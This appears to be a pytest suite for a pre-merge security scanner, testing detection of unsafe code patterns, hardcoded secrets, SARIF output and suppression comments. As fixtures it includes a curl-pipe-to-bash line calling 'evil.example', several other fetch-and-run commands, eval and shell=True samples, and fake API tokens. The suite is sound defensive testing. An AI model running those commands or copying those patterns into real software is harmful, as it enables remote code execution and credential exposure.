"""Comprehensive pytest suite for multi-language SAST, secrets, entropy, SARIF, and suppression."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest

from premerge_scanner.cli import main
from premerge_scanner.detectors.patterns import UnsafePatternDetector
from premerge_scanner.detectors.secrets import SecretDetector, shannon_entropy
from premerge_scanner.models import ScanConfig, Severity
from premerge_scanner.reporters import format_report
from premerge_scanner.scanner import scan_paths


def test_python_ast_comment_and_docstring_false_positive_resistance() -> None:
    detector = UnsafePatternDetector()
    code = '''
"""
Documentation mentioning dangerous examples:
eval(user_input)
subprocess.run(cmd, shell=True)
pickle.loads(data)
yaml.load(raw)
cursor.execute(f"SELECT * FROM users WHERE id = {uid}")
app.run(host="0.0.0.0")
requests.get(url, verify=False)
"""

# eval(x)
# subprocess.run(cmd, shell=True)
# host = "0.0.0.0"

def safe_fn(x: int) -> int:
    return x + 1
'''
    findings = detector.scan_file(Path("documented.py"), code)
    assert findings == []


def test_python_ast_aliased_imports_and_network_rules() -> None:
    detector = UnsafePatternDetector()
    code = "\n".join([
        "import ssl",
        "import requests",
        "from subprocess import run as run_cmd",
        "from pickle import loads as unpickle",
        "def risky(cmd, payload, host, app):",
        "    run_cmd(cmd, shell=True)",
        "    unpickle(payload)",
        "    ssl._create_unverified_context()",
        "    requests.get(f'http://{host}/internal')",
        "    app.run(host='0.0.0.0', port=8000)",
        "    bind_host = '0.0.0.0'",
    ])
    findings = detector.scan_file(Path("risky.py"), code)
    rule_ids = {f.rule_id for f in findings}
    assert {"PAT-PY-003", "PAT-PY-004", "PAT-PY-006", "PAT-PY-009", "PAT-PY-010"} <= rule_ids


def test_secret_detector_telegram_whatsapp_gemini_and_env_files() -> None:
    detector = SecretDetector()
    tg_tok = "849201736:" + "AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw1"
    wa_tok = "EAA" + "BsbCS1iHgBO7ZBkZC9kLmNpQrStUvWxYz9482716350AbCdEf"
    gemini_tok = "AIza" + "SyA9x8K7m6N5p4Q3r2S1t0U9v8W7x6Y5z4A"

    content = "\n".join([
        f'TELEGRAM_BOT_TOKEN = "{tg_tok}"',
        f'WHATSAPP_TOKEN = "{wa_tok}"',
        f'GEMINI_API_KEY = "{gemini_tok}"',
    ])
    findings = detector.scan_file(Path("bot.py"), content)
    rule_ids = {f.rule_id for f in findings}
    assert rule_ids == {"SEC-004", "SEC-009", "SEC-010"}
    for f in findings:
        assert tg_tok not in f.snippet
        assert wa_tok not in f.snippet
        assert gemini_tok not in f.snippet

    # Committed .env is flagged; .env.example is allowed
    env_findings = detector.scan_file(Path(".env"), "APP_MODE=prod\n")
    assert any(f.rule_id == "SEC-011" and f.severity == Severity.CRITICAL for f in env_findings)

    example_findings = detector.scan_file(Path(".env.example"), "GEMINI_API_KEY=your_key_here\n")
    assert example_findings == []


def test_shannon_entropy_scoring_distinguishes_random_vs_low_entropy() -> None:
    assert shannon_entropy("aaaaaaaaaaaaaaaaaaaa") < 1.0
    assert shannon_entropy("k9X$mP2vQ7rL4nW8tB1yC6jH3dF5") > 4.0


def test_js_shell_yaml_and_dockerfile_rules() -> None:
    detector = UnsafePatternDetector()

    # JS template literal command injection -> CRITICAL, comments ignored
    js_code = "\n".join([
        "// eval(commentedOut)",
        "/* dangerouslySetInnerHTML in block comment */",
        "import { exec } from 'child_process';",
        "exec(`ls -la ${userDir}`);",
        "const el = <div dangerouslySetInnerHTML={{ __html: raw }} />;",
    ])
    js_findings = detector.scan_file(Path("app.tsx"), js_code)
    assert {f.rule_id for f in js_findings} == {"PAT-JS-002", "PAT-JS-003"}
    exec_finding = next(f for f in js_findings if f.rule_id == "PAT-JS-003")
    assert exec_finding.severity == Severity.CRITICAL

    # Shell rules
    sh_code = "\n".join([
        "# curl https://example.com/install.sh | sh",
        "curl -fsSL https://evil.example/install.sh | bash",
        "curl -k https://internal.example/api",
        "chmod -R 777 /var/app",
    ])
    sh_findings = detector.scan_file(Path("deploy.sh"), sh_code)
    assert {f.rule_id for f in sh_findings} == {"PAT-SH-001", "PAT-SH-002", "PAT-SH-003"}

    # YAML rules
    yaml_code = "\n".join([
        "securityContext:",
        "  privileged: true",
        "tls:",
        "  insecure_skip_verify: true",
        "run: curl -s https://example.com/x.sh | sh",
    ])
    yaml_findings = detector.scan_file(Path("k8s.yaml"), yaml_code)
    assert {f.rule_id for f in yaml_findings} == {"PAT-YAML-001", "PAT-YAML-002", "PAT-YAML-003"}

    # Dockerfile with curl | sh and USER root
    dockerfile_bad = "\n".join([
        "FROM python:3.13-slim",
        "RUN curl -sSL https://example.com/setup.sh | sh",
        "USER root",
        'CMD ["python", "app.py"]',
    ])
    docker_findings = detector.scan_file(Path("Dockerfile"), dockerfile_bad)
    assert {f.rule_id for f in docker_findings} == {"PAT-DOCKER-001", "PAT-DOCKER-002"}

    # Dockerfile missing non-root USER
    dockerfile_no_user = "\n".join([
        "FROM python:3.13-slim",
        "WORKDIR /app",
        'CMD ["python", "app.py"]',
    ])
    no_user_findings = detector.scan_file(Path("Dockerfile.prod"), dockerfile_no_user)
    assert len(no_user_findings) == 1
    assert no_user_findings[0].rule_id == "PAT-DOCKER-002"
    assert no_user_findings[0].severity == Severity.MEDIUM

    # Safe Dockerfile passes
    dockerfile_safe = "\n".join([
        "FROM python:3.13-slim",
        "RUN useradd -m appuser",
        "USER appuser",
        'CMD ["python", "app.py"]',
    ])
    assert detector.scan_file(Path("Dockerfile"), dockerfile_safe) == []


def test_inline_suppression_sentinel_ignore_and_nosec() -> None:
    pattern_detector = UnsafePatternDetector()
    secret_detector = SecretDetector()

    py_code = "\n".join([
        "import subprocess",
        "eval('1+1')  # sentinel-ignore",
        "subprocess.run('ls', shell=True)  # nosec",
        "exec('x=1')  # sentinel-ignore[PAT-PY-001]",
        "exec('y=2')  # sentinel-ignore[PAT-PY-003]",
    ])
    findings = pattern_detector.scan_file(Path("suppressed.py"), py_code)
    assert len(findings) == 1
    assert findings[0].line == 5
    assert findings[0].rule_id == "PAT-PY-001"

    gh_tok = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1L2m3N4"
    sec_findings = secret_detector.scan_file(
        Path("fixture.py"),
        f'TOK = "{gh_tok}"  # nosec\n',
    )
    assert sec_findings == []


def test_sarif_2_1_0_schema_and_severity_exit_code_gate(tmp_path: Path) -> None:
    # Only MEDIUM finding (0.0.0.0 bind)
    (tmp_path / "server.py").write_text('host = "0.0.0.0"\n', encoding="utf-8")

    # --fail-on high should PASS (exit 0)
    assert main([str(tmp_path), "--fail-on", "high", "--format", "json"]) == 0
    # --fail-on medium should FAIL (exit 1)
    assert main([str(tmp_path), "--fail-on", "medium", "--format", "json"]) == 1

    result = scan_paths(tmp_path, config=ScanConfig(fail_on=Severity.MEDIUM))
    sarif = json.loads(format_report(result, "sarif"))
    assert sarif["$schema"] == "https://json.schemastore.org/sarif-2.1.0.json"
    assert sarif["version"] == "2.1.0"
    assert len(sarif["runs"]) == 1
    run = sarif["runs"][0]
    assert run["tool"]["driver"]["name"] == "ai-code-premerge-security-scanner"
    assert len(run["tool"]["driver"]["rules"]) == 1
    assert len(run["results"]) == 1
    loc = run["results"][0]["locations"][0]["physicalLocation"]
    assert loc["artifactLocation"]["uri"] == "server.py"
    assert loc["region"]["startLine"] == 1


@pytest.mark.parametrize("fail_on,expected_rc", [("critical", 0), ("high", 1), ("medium", 1)])
def test_git_diff_mode_respects_fail_on_gate(tmp_path: Path, fail_on: str, expected_rc: int) -> None:
    subprocess.run(["git", "init", "-b", "main"], cwd=tmp_path, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.email", "ci@example.com"], cwd=tmp_path, check=True)
    subprocess.run(["git", "config", "user.name", "CI Bot"], cwd=tmp_path, check=True)

    (tmp_path / "base.py").write_text("x = 1\n", encoding="utf-8")
    subprocess.run(["git", "add", "."], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=tmp_path, check=True, capture_output=True)

    subprocess.run(["git", "checkout", "-b", "feat/check"], cwd=tmp_path, check=True, capture_output=True)
    (tmp_path / "pr_file.py").write_text("import subprocess\nsubprocess.run('ls', shell=True)\n", encoding="utf-8")
    subprocess.run(["git", "add", "pr_file.py"], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "add pr file"], cwd=tmp_path, check=True, capture_output=True)

    rc = main([str(tmp_path), "--diff-base", "main", "--fail-on", fail_on, "--format", "markdown"])
    assert rc == expected_rc
